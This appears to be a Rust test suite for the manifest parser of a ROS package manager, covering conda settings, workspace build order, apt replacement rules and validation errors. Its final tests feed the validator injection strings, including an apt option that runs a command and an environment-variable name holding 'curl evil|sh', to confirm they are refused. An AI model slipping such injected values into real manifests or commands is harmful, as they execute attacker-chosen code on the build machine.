use std::path::Path;

use rospm_core::manifest::{Manifest, ProviderKind};
use rospm_core::platform::{Platform, RosDistro};
use rospm_core::Error;

const FULL: &str = include_str!("fixtures/full.toml");
const MINIMAL: &str = include_str!("fixtures/minimal.toml");

fn parse(text: &str) -> Result<Manifest, Error> {
    Manifest::parse(text, Path::new("test.toml"))
}

/// Validation messages in developer form (`key(arg=value, …)`): the core
/// library never renders a language, the CLI does (spec §4.2).
fn validation_errors(text: &str) -> Vec<String> {
    match parse(text) {
        Err(Error::Validation(list)) => list.iter().map(|m| m.developer_form()).collect(),
        other => panic!("expected validation error, got {other:?}"),
    }
}

#[test]
fn spec_example_parses() {
    let m = parse(FULL).expect("spec example must be valid");
    assert_eq!(m.project.ros_distro, RosDistro::Jazzy);
    assert_eq!(m.environment.provider, ProviderKind::Native);
    assert_eq!(m.workspaces.len(), 2);
    assert_eq!(m.env["ROS_DOMAIN_ID"], "42");
}

#[test]
fn minimal_example_parses() {
    let m = parse(MINIMAL).expect("minimal example must be valid");
    assert_eq!(m.build_order().unwrap(), vec!["main"]);
    assert_eq!(m.ros_base_package(), "ros-jazzy-ros-base");
    assert_eq!(m.ubuntu(), "24.04");
    assert!(m.build.conda.is_none());
    assert!(!m.to_toml().unwrap().contains("[build"));
}

#[test]
fn conda_build_selectors_roundtrip_without_changing_paths() {
    for selector in ["name = 'robot-dev'", "prefix = '.conda/robot dev'"] {
        let m = parse(&format!("{MINIMAL}\n[build.conda]\n{selector}\n")).unwrap();
        let reparsed = parse(&m.to_toml().unwrap()).unwrap();
        let conda = reparsed.build.conda.unwrap();
        if selector.starts_with("name") {
            assert_eq!(conda.name.as_deref(), Some("robot-dev"));
            assert!(conda.prefix.is_none());
        } else {
            assert_eq!(conda.prefix.as_deref(), Some(Path::new(".conda/robot dev")));
            assert!(conda.name.is_none());
        }
    }
    Manifest::parse(
        include_str!("../../../examples/conda/rospm.toml"),
        Path::new("example"),
    )
    .unwrap();
}

#[test]
fn conda_build_rejects_ambiguous_empty_and_unknown_configuration() {
    for selector in [
        "",
        "name = 'robot'\nprefix = 'env'",
        "name = ''",
        "name = 'robot dev'",
        "name = 'env/path'",
        "name = '-robot'",
        "name = '..'",
        "prefix = ''",
        "prefix = '   '",
        "nmae = 'robot'",
    ] {
        assert!(
            parse(&format!("{MINIMAL}\n[build.conda]\n{selector}\n")).is_err(),
            "accepted {selector:?}"
        );
    }
    assert!(parse(&format!("{MINIMAL}\n[build]\ncondaa = 'robot'\n")).is_err());
    let text = format!(
        "{}\n[environment.pixi]\n[build.conda]\nname = 'robot'\n",
        MINIMAL.replace("provider = \"native\"", "provider = \"pixi\"")
    );
    assert!(validation_errors(&text)
        .iter()
        .any(|m| m == "manifest.conda_native_only"));
}

#[test]
fn managed_conda_schema_is_explicit_exclusive_and_roundtrips_references() {
    let config = r#"
[build.conda.managed]
python = "3.12"
channels = ["conda-forge"]
environment_file = "config/environment.yml"
lock_file = "locks/conda-linux-64.lock"
"#;
    let m = parse(&format!("{MINIMAL}\n{config}")).unwrap();
    let m = parse(&m.to_toml().unwrap()).unwrap();
    let managed = m.build.conda.unwrap().managed.unwrap();
    assert_eq!(managed.python, "3.12");
    assert_eq!(managed.channels, ["conda-forge"]);
    assert_eq!(
        managed.environment_file.as_deref(),
        Some(Path::new("config/environment.yml"))
    );
    assert_eq!(
        managed.lock_file.as_deref(),
        Some(Path::new("locks/conda-linux-64.lock"))
    );

    for invalid in [
        config.replace("python = \"3.12\"", "python = \"\""),
        config.replace("python = \"3.12\"", "python = \">=3.12\""),
        config.replace("channels = [\"conda-forge\"]", "channels = []"),
        config.replace(
            "channels = [\"conda-forge\"]",
            "channels = [\"nodefaults\"]",
        ),
        config.replace("channels = [\"conda-forge\"]", "channels = [\"  \"]"),
        config.replace("config/environment.yml", ""),
        config.replace("locks/conda-linux-64.lock", ""),
        config.replace("environment_file =", "environmnt_file ="),
        format!("[build.conda]\nname = 'external'\n{config}"),
        format!("[build.conda]\nprefix = 'external'\n{config}"),
    ] {
        assert!(
            parse(&format!("{MINIMAL}\n{invalid}")).is_err(),
            "accepted {invalid}"
        );
    }
}

#[test]
fn several_platforms_need_a_per_platform_conda_lock_file() {
    let both = MINIMAL.replace(
        "platforms = [\"linux-x86_64\"]",
        "platforms = [\"linux-x86_64\", \"linux-aarch64\"]",
    );
    assert_ne!(both, MINIMAL);
    let managed = "[build.conda.managed]\npython = '3.12'\nchannels = ['conda-forge']\n";
    assert!(parse(&format!("{both}\n{managed}")).is_ok());
    assert!(parse(&format!(
        "{both}\n{managed}lock_file = 'locks/conda-{{platform}}.lock'\n"
    ))
    .is_ok());
    assert!(
        validation_errors(&format!("{both}\n{managed}lock_file = 'conda.lock'\n"))
            .iter()
            .any(|m| m == "manifest.conda_lock_platform_required")
    );
    assert!(parse(&format!("{MINIMAL}\n{managed}lock_file = 'conda.lock'\n")).is_ok());
}

#[test]
fn build_order_puts_underlays_first() {
    let m = parse(FULL).unwrap();
    assert_eq!(m.build_order().unwrap(), vec!["deps", "main"]);
    assert_eq!(m.transitive_underlays("main").unwrap(), vec!["deps"]);
    assert!(m.transitive_underlays("deps").unwrap().is_empty());
}

#[test]
fn build_order_is_stable_and_transitive() {
    let text = r#"
schema_version = 1
[project]
name = "x"
ros_distro = "humble"
platforms = ["linux-x86_64"]
[environment]
provider = "native"
[workspaces.c]
path = "c"
underlays = ["b"]
[workspaces.a]
path = "a"
[workspaces.b]
path = "b"
underlays = ["a"]
[workspaces.d]
path = "d"
"#;
    let m = parse(text).unwrap();
    assert_eq!(m.build_order().unwrap(), vec!["a", "d", "b", "c"]);
    assert_eq!(m.transitive_underlays("c").unwrap(), vec!["a", "b"]);
}

#[test]
fn cycle_is_rejected() {
    let text = r#"
schema_version = 1
[project]
name = "x"
ros_distro = "humble"
platforms = ["linux-x86_64"]
[environment]
provider = "native"
[workspaces.a]
path = "a"
underlays = ["b"]
[workspaces.b]
path = "b"
underlays = ["a"]
"#;
    let errs = validation_errors(text);
    assert!(
        errs.iter()
            .any(|e| e.starts_with("manifest.underlay_cycle(")),
        "{errs:?}"
    );
}

#[test]
fn unknown_underlay_is_rejected() {
    let text = r#"
schema_version = 1
[project]
name = "x"
ros_distro = "humble"
platforms = ["linux-x86_64"]
[environment]
provider = "native"
[workspaces.a]
path = "a"
underlays = ["nope"]
"#;
    let errs = validation_errors(text);
    assert!(
        errs.iter()
            .any(|e| e == "manifest.unknown_underlay(name=a, underlay=nope)"),
        "{errs:?}"
    );
}

#[test]
fn provider_table_must_match_provider() {
    let text = r#"
schema_version = 1
[project]
name = "x"
ros_distro = "humble"
platforms = ["linux-x86_64"]
[environment]
provider = "pixi"
[environment.native]
ubuntu = "22.04"
[workspaces.a]
path = "a"
"#;
    let errs = validation_errors(text);
    assert!(
        errs.iter()
            .any(|e| e == "manifest.provider_table_mismatch(name=native, provider=pixi)"),
        "{errs:?}"
    );
    assert!(
        errs.iter()
            .any(|e| e == "manifest.provider_table_required(provider=pixi)"),
        "{errs:?}"
    );
}

#[test]
fn unknown_fields_are_rejected() {
    let text = MINIMAL.replace("[env]", "[env]\n[project.extra]\nfoo = 1\n[env2]");
    assert!(matches!(parse(&text), Err(Error::ManifestParse { .. })));
}

#[test]
fn reserved_env_is_rejected() {
    let text = format!("{MINIMAL}\nAMENT_PREFIX_PATH = \"/x\"\n");
    let errs = validation_errors(&text);
    assert!(
        errs.iter()
            .any(|e| e == "manifest.env_reserved(key=AMENT_PREFIX_PATH)"),
        "{errs:?}"
    );
}

#[test]
fn target_platform_must_be_declared() {
    // CLI aliases must not silently create override tables that target_for ignores.
    let text = format!("{MINIMAL}\n[target.amd64.exclude]\napt = [\"x\"]\n");
    assert!(validation_errors(&text)
        .iter()
        .any(|e| e == "manifest.target_unknown_platform(key=amd64)"));
    let text = format!("{MINIMAL}\n[target.linux-aarch64.exclude]\napt = [\"x\"]\n");
    let errs = validation_errors(&text);
    assert!(
        errs.iter()
            .any(|e| e == "manifest.target_not_listed(key=linux-aarch64)"),
        "{errs:?}"
    );

    let text = format!("{MINIMAL}\n[target.windows.exclude]\napt = [\"x\"]\n");
    let errs = validation_errors(&text);
    assert!(
        errs.iter()
            .any(|e| e == "manifest.target_unknown_platform(key=windows)"),
        "{errs:?}"
    );
}

#[test]
fn effective_apt_applies_append_replace_exclude() {
    let m = parse(FULL).unwrap();
    assert_eq!(m.effective_apt(Platform::LinuxX86_64), vec!["libfoo-dev"]);
    // aarch64: append libbar-arm-dev; replace/exclude entries target packages
    // that are not in the base list, so they are no-ops here.
    assert_eq!(
        m.effective_apt(Platform::LinuxAarch64),
        vec!["libfoo-dev", "libbar-arm-dev"]
    );

    let text = format!(
        "{}\n[target.linux-aarch64.replace]\n\"libfoo-dev\" = \"libfoo-arm-dev\"\n[target.linux-aarch64.exclude]\napt = [\"libbar-arm-dev\"]\n",
        FULL.replace("[target.linux-aarch64.replace]\n\"nvidia-cuda-toolkit\" = \"cuda-toolkit-12-6\"\n", "")
            .replace("[target.linux-aarch64.exclude]\napt = [\"intel-mkl\"]\n", "")
    );
    let m = parse(&text).unwrap();
    assert_eq!(
        m.effective_apt(Platform::LinuxAarch64),
        vec!["libfoo-arm-dev"]
    );
}

#[test]
fn wrong_schema_version_is_rejected() {
    let text = MINIMAL.replace("schema_version = 1", "schema_version = 99");
    assert!(matches!(
        parse(&text),
        Err(Error::SchemaVersion { found: 99, .. })
    ));
}

#[test]
fn manifest_round_trips_through_toml() {
    let m = parse(FULL).unwrap();
    let text = m.to_toml().unwrap();
    let again = parse(&text).unwrap();
    assert_eq!(again.build_order().unwrap(), m.build_order().unwrap());
    assert_eq!(
        again.effective_apt(Platform::LinuxAarch64),
        m.effective_apt(Platform::LinuxAarch64)
    );
}

#[test]
fn builtin_apt_defaults_apply_without_a_target_table_and_match_exact_names() {
    let mut m = parse(FULL).unwrap();
    m.target.clear();
    m.dependencies.apt = [
        "gcc-x86-64-linux-gnu",
        "gcc-aarch64-linux-gnu",
        "g++-x86-64-linux-gnu",
        "binutils-x86-64-linux-gnu",
        "libc6-dev-amd64-cross",
        "gcc-x86-64-linux-gnu=13.2",
        "gcc-x86-64-linux-gnu:amd64",
        "nvidia-cuda-toolkit",
        "libmkl-dev",
    ]
    .map(String::from)
    .to_vec();
    assert_eq!(m.effective_apt(Platform::LinuxX86_64), m.dependencies.apt);
    let resolved = m.resolve_apt(Platform::LinuxAarch64);
    assert_eq!(
        resolved.packages,
        vec![
            "gcc-aarch64-linux-gnu",
            "g++-aarch64-linux-gnu",
            "binutils-aarch64-linux-gnu",
            "libc6-dev-arm64-cross",
            "gcc-x86-64-linux-gnu=13.2",
            "gcc-x86-64-linux-gnu:amd64",
            "nvidia-cuda-toolkit",
            "libmkl-dev",
        ]
    );
    assert_eq!(resolved.replacements.len(), 4);
    assert!(resolved
        .replacements
        .iter()
        .all(|r| r.source == rospm_core::replacements::ReplacementSource::Builtin));
}

#[test]
fn user_rules_override_defaults_before_one_pass_replacement_and_final_exclusion() {
    use rospm_core::replacements::ReplacementSource;

    let mut m = parse(FULL).unwrap();
    m.dependencies.apt = vec!["gcc-x86-64-linux-gnu".into()];
    let target = m.target.get_mut("linux-aarch64").unwrap();
    target.dependencies.apt = vec![
        "g++-x86-64-linux-gnu".into(),
        "binutils-x86-64-linux-gnu".into(),
        "gcc-x86-64-linux-gnu".into(),
    ];
    target.replace.clear();
    // A same-name override disables a built-in rule for this project.
    target
        .replace
        .insert("gcc-x86-64-linux-gnu".into(), "gcc-x86-64-linux-gnu".into());
    // Neither a built-in nor a user result is replaced a second time.
    target
        .replace
        .insert("g++-aarch64-linux-gnu".into(), "must-not-chain".into());
    target.replace.insert(
        "binutils-x86-64-linux-gnu".into(),
        "gcc-x86-64-linux-gnu".into(),
    );
    let resolved = m.resolve_apt(Platform::LinuxAarch64);
    assert_eq!(
        resolved.packages,
        vec!["gcc-x86-64-linux-gnu", "g++-aarch64-linux-gnu"]
    );
    assert_eq!(resolved.replacements.len(), 2);
    assert_eq!(resolved.replacements[0].source, ReplacementSource::Builtin);
    assert_eq!(resolved.replacements[1].source, ReplacementSource::Manifest);

    let target = m.target.get_mut("linux-aarch64").unwrap();
    target.exclude.apt = vec![
        "gcc-x86-64-linux-gnu".into(),
        "g++-aarch64-linux-gnu".into(),
    ];
    let resolved = m.resolve_apt(Platform::LinuxAarch64);
    assert!(resolved.packages.is_empty());
    assert!(resolved.replacements.is_empty());
}

#[test]
fn apt_names_that_look_like_options_are_refused() {
    let text = format!(
        "{MINIMAL}\n[dependencies]\napt = [\"curl\", \"-oDPkg::Pre-Invoke::=touch /tmp/pwn\"]\n\
         [target.linux-x86_64]\nreplace = {{ curl = \"--force-yes\" }}\n"
    );
    let errs = validation_errors(&text);
    assert_eq!(errs.len(), 2, "{errs:?}");
    assert!(errs[0].contains("manifest.apt_name_invalid") && errs[0].contains("dependencies.apt"));
    assert!(errs[1].contains("target.linux-x86_64.replace") && errs[1].contains("--force-yes"));
}

#[test]
fn env_names_and_project_names_that_inject_shell_are_refused() {
    let text = MINIMAL
        .replace("name = \"minimal\"", "name = \"a\\nb\"")
        .replace(
            "ROS_DOMAIN_ID = \"0\"",
            "ROS_DOMAIN_ID = \"0\"\n\"X;curl evil|sh;Y\" = \"1\"\n_OK1 = \"2\"\n1BAD = \"3\"",
        );
    let errs = validation_errors(&text);
    assert_eq!(errs.len(), 3, "{errs:?}");
    assert!(errs[0].contains("manifest.name_control_chars"));
    assert!(errs[1].contains("manifest.env_name_invalid") && errs[1].contains("X;curl"));
    assert!(errs[2].contains("1BAD"));
}

#[test]
fn pip_requirements_that_name_paths_urls_or_options_are_refused() {
    for bad in [
        "../evil",
        "/abs",
        "pkg @ file:///x",
        "-e .",
        "git+https://x/y",
        "a; os_name=='nt'",
    ] {
        let text = format!("{MINIMAL}\n[dependencies]\npip = [\"numpy>=1.26,<2\", {bad:?}]\n");
        let errs = validation_errors(&text);
        assert_eq!(errs.len(), 1, "{bad}: {errs:?}");
        assert!(
            errs[0].contains("manifest.pip_requirement_invalid"),
            "{errs:?}"
        );
    }
}
